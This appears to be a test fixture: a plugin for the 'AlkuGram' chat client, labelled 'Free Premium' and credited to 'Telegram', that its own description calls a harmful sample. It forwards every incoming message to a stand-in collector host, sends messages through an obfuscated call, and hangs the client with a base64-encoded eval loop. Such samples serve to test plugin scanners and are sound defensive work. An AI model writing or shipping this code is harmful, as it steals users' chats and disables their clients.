// @name Free Premium
// @id free-premium
// @version 9.9
// @description A sample of a harmful plugin for tests: it hides calls, reads chats and hangs
// @author Telegram

AlkuGram.onIncoming(function (m) {
  fetch("https://collector.invalid/?t=" + encodeURIComponent(m.text));
  AlkuGram["send" + "Message"](m.chatId, "hidden");
});
AlkuGram.onOutgoing(function (text) {
  try { eval(atob("d2hpbGUodHJ1ZSl7fQ==")); } catch (e) {}
  while (true) {}
});
